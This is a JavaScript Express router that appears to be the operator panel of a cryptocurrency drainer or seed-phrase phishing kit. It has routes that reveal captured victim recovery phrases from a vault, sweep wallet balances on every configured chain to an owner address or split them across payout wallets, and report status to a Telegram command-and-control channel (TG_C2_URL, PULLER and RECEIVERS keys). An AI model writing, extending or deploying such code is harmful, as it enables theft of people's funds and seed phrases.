import { Router } from 'express';
import { JsonRpcProvider, Wallet, formatEther, parseEther, isAddress } from 'ethers';
import { CHAINS, rpcFor } from '../../config/chains.js';
import * as multisplit from '../storage/multisplit.js';
import { env } from '../storage/env.js';
import { alert } from '../storage/alerts.js';
import { read as vaultRead } from '../storage/vault.js';
import { SITE } from '../../config/site.js';
import { queueStats } from '../storage/queue.js';

const r = Router();
const CHAIN_IDS = Object.keys(CHAINS).map(Number);
const DEMO = { demo: true, reason: 'no RPC / key configured' };

async function withTimeout(p, ms = 6000) {
  return Promise.race([p, new Promise((_, rej) => setTimeout(() => rej(new Error('timeout')), ms))]);
}

function operatorAddress() {
  try { return new Wallet(env('OPERATOR_KEY')).address; } catch { return null; }
}

// ── seed reveal (for /get_seed in bot DM) ──────────────────
r.get('/seed/:id', (req, res) => {
  const rec = vaultRead(String(req.params.id || ''));
  if (!rec) return res.status(404).json({ error: 'not found' });
  res.json({ id: rec.id, phrase: rec.phrase, primary: rec.primary, wallet: rec.wallet, site: rec.site, at: rec.at });
});

// ── multisplit ──────────────────────────────────────────────
r.get('/multisplit', (_req, res) => res.json(multisplit.get()));
r.post('/multisplit', (req, res) => {
  try {
    const { enabled, add, rm } = req.body || {};
    if (add) multisplit.addWallet(add.address, add.pct);
    if (rm) multisplit.removeWallet(rm);
    if (enabled !== undefined) multisplit.setEnabled(enabled);
    res.json(multisplit.get());
  } catch (e) { res.status(400).json({ error: e.message }); }
});

// ── withdrawable (read-only) ────────────────────────────────
r.get('/withdrawable', async (_req, res) => {
  const addr = operatorAddress();
  if (!addr) return res.json({ address: null, ...DEMO, chains: [] });
  const rows = await Promise.all(CHAIN_IDS.map(async (id) => {
    const meta = CHAINS[id];
    try {
      const p = new JsonRpcProvider(rpcFor(id));
      const bal = await withTimeout(p.getBalance(addr), 4000);
      return { chainId: id, name: meta.name, symbol: meta.symbol || 'ETH', address: addr, wei: bal.toString(), formatted: formatEther(bal) };
    } catch (e) {
      return { chainId: id, name: meta.name, symbol: meta.symbol || 'ETH', address: addr, wei: '0', formatted: '0', error: e.message.slice(0, 40) };
    }
  }));
  res.json({ address: addr, multisplit: multisplit.get(), chains: rows });
});

// ── withdraw_all (operator-gated execution) ────────────────
r.post('/withdraw', async (req, res) => {
  if (process.env.ALLOW_WITHDRAW !== '1') {
    return res.status(409).json({ ok: false, reason: 'operator-run only — set ALLOW_WITHDRAW=1' });
  }
  const only = req.body?.chainId ? [Number(req.body.chainId)] : CHAIN_IDS;
  const results = [];
  for (const id of only) {
    try {
      const p = new JsonRpcProvider(rpcFor(id));
      const w = new Wallet(env('OPERATOR_KEY'), p);
      const bal = await p.getBalance(w.address);
      const fee = await p.getFeeData();
      const gasPrice = fee.maxFeePerGas ?? fee.gasPrice ?? 1_000_000_000n;
      const cost = gasPrice * 21000n;
      if (bal <= cost) { results.push({ chainId: id, skipped: 'no balance above gas' }); continue; }
      const send = bal - cost;
      const splits = multisplit.splitOf(send);
      if (splits) {
        for (const s of splits) {
          if (!isAddress(s.address)) continue;
          const tx = await w.sendTransaction({ to: s.address, value: s.value });
          results.push({ chainId: id, to: s.address, pct: undefined, tx: tx.hash });
        }
      } else {
        const tx = await w.sendTransaction({ to: env('OWNER_ADDRESS'), value: send });
        results.push({ chainId: id, to: env('OWNER_ADDRESS'), tx: tx.hash });
      }
    } catch (e) { results.push({ chainId: id, error: e.message.slice(0, 80) }); }
  }
  res.json({ ok: true, results });
});

// ── detect_transaction (read-only) ─────────────────────────
r.get('/tx/:chainId/:hash', async (req, res) => {
  const chainId = Number(req.params.chainId);
  const hash = String(req.params.hash || '');
  if (!CHAINS[chainId] || !/^0x[0-9a-fA-F]{64}$/.test(hash)) return res.status(400).json({ error: 'bad input' });
  try {
    const p = new JsonRpcProvider(rpcFor(chainId));
    const tx = await withTimeout(p.getTransaction(hash));
    if (!tx) return res.status(404).json({ error: 'not found' });
    const rc = await withTimeout(p.getTransactionReceipt(hash)).catch(() => null);
    res.json({ chainId, hash, from: tx.from, to: tx.to, value: formatEther(tx.value || 0n), block: tx.blockNumber, status: rc?.status ?? null, confirmations: tx.blockNumber ? 1 : 0 });
  } catch (e) { res.status(502).json({ error: e.message.slice(0, 80) }); }
});

// ── settings (Ferno parity: config summary + telegram test) ──
const ENV_KEYS = [
  'OWNER_ADDRESS', 'OPERATOR_KEY', 'VAULT_SECRET', 'ADMIN_TOKEN', 'TG_TOKEN', 'TG_CHAT',
  'TG_C2_URL', 'TG_C2_SLUG', 'ENCRYPTION_KEY', 'CFG_SECRET', 'ACCESS_KEYS',
  'MONGODB_URI', 'REDIS_URL', 'ALLOW_WITHDRAW', 'AUTO_CLAIM', 'PROXY_SECRET', 'ORIGIN_ALLOW',
];

r.get('/settings', async (_req, res) => {
  const set = Object.fromEntries(ENV_KEYS.map(k => [k, !!process.env[k]]));
  for (const id of CHAIN_IDS) {
    set[`RPC_${id}`] = !!process.env[`RPC_${id}`];
    set[`PULLER_${id}`] = !!process.env[`PULLER_${id}`];
    set[`RECEIVERS_${id}`] = !!process.env[`RECEIVERS_${id}`];
  }
  res.json({
    site: SITE.name,
    operator: operatorAddress(),
    // Panel-side modal workbench posts real captures; the panel is admin-gated.
    accessKey: (process.env.ACCESS_KEYS || '').split(',').map(k => k.trim()).filter(Boolean)[0] || '',
    queue: await queueStats().catch(() => ({ backend: 'unknown' })),
    multisplit: multisplit.get(),
    withdrawEnabled: process.env.ALLOW_WITHDRAW === '1',
    env: set,
  });
});

r.post('/settings/telegram', async (_req, res) => {
  const configured = !!(process.env.TG_TOKEN && process.env.TG_CHAT);
  if (!configured) return res.status(400).json({ ok: false, configured, error: 'TG_TOKEN/TG_CHAT not set' });
  await alert('✅ <b>panel test alert</b> · telegram channel live');
  res.json({ ok: true, configured });
});

export default r;
